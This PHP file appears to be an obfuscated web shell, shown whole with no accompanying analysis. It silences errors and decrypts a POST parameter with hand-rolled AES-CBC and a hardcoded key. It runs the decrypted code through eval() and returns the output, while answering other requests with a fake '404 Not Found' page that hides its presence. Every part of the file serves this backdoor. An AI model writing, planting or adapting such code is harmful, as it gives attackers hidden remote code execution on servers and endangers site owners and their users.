<?php
/* 38bdb927b061 */
/* b8bf7715ad37 */
/* c22986575755 */
/* 26cbab199015 */
/* 9c5c44abf774 */
function rbkd3gvtp($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$ksknu='e45e329feb5d925b';
function pf7x3o7s($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function tfe4q6t($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function lr6e38av(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=pf7x3o7s($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^tfe4q6t($s,1)^tfe4q6t($s,2)^tfe4q6t($s,3)^tfe4q6t($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function xa8ac7asy($key){$tr=lr6e38av();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$s81m=$w[$i-1];if($i%4==0){$s81m=array($s81m[1],$s81m[2],$s81m[3],$s81m[0]);for($j=0;$j<4;$j++){$s81m[$j]=$sb[$s81m[$j]];}$s81m[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$s81m[0],$w[$i-4][1]^$s81m[1],$w[$i-4][2]^$s81m[2],$w[$i-4][3]^$s81m[3]);}return $w;}
function wk8w3d8i(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function hc2u7b1(&$st){for($r=1;$r<4;$r++){$s81m=array();for($c=0;$c<4;$c++){$s81m[($c+$r)%4]=$st[$r][$c];}$st[$r]=$s81m;}}
function b67brf(&$st){$tr=lr6e38av();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function jqa18il(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=pf7x3o7s($a0,14)^pf7x3o7s($a1,11)^pf7x3o7s($a2,13)^pf7x3o7s($a3,9);$st[1][$c]=pf7x3o7s($a0,9)^pf7x3o7s($a1,14)^pf7x3o7s($a2,11)^pf7x3o7s($a3,13);$st[2][$c]=pf7x3o7s($a0,13)^pf7x3o7s($a1,9)^pf7x3o7s($a2,14)^pf7x3o7s($a3,11);$st[3][$c]=pf7x3o7s($a0,11)^pf7x3o7s($a1,13)^pf7x3o7s($a2,9)^pf7x3o7s($a3,14);}}
function b147b($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}wk8w3d8i($st,$w,10);for($rd=9;$rd>=1;$rd--){hc2u7b1($st);b67brf($st);wk8w3d8i($st,$w,$rd);jqa18il($st);}hc2u7b1($st);b67brf($st);wk8w3d8i($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function mgt0wiop($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function y6goty($data,$key){$w=xa8ac7asy($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=b147b($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function pek0zszpf($data){$y1vqkh='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$y1vqkh[($b>>4)&15].$y1vqkh[$b&15];}return $out;}
function ks57luq($data,$key){$w=xa8ac7asy($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=b147b($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$mt347b=$_POST['d'];
$z1re=y6goty(mgt0wiop($mt347b),$ksknu);
$tf273=explode('|',$z1re,2);
$luxi=$tf273[0];
$pjv6n=$tf273[1];
if(isset($tf273[1])&&$tf273[1]!==''){
	ob_start();
	eval($pjv6n);
	$u7d2yl=ob_get_clean();
	echo $u7d2yl;
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
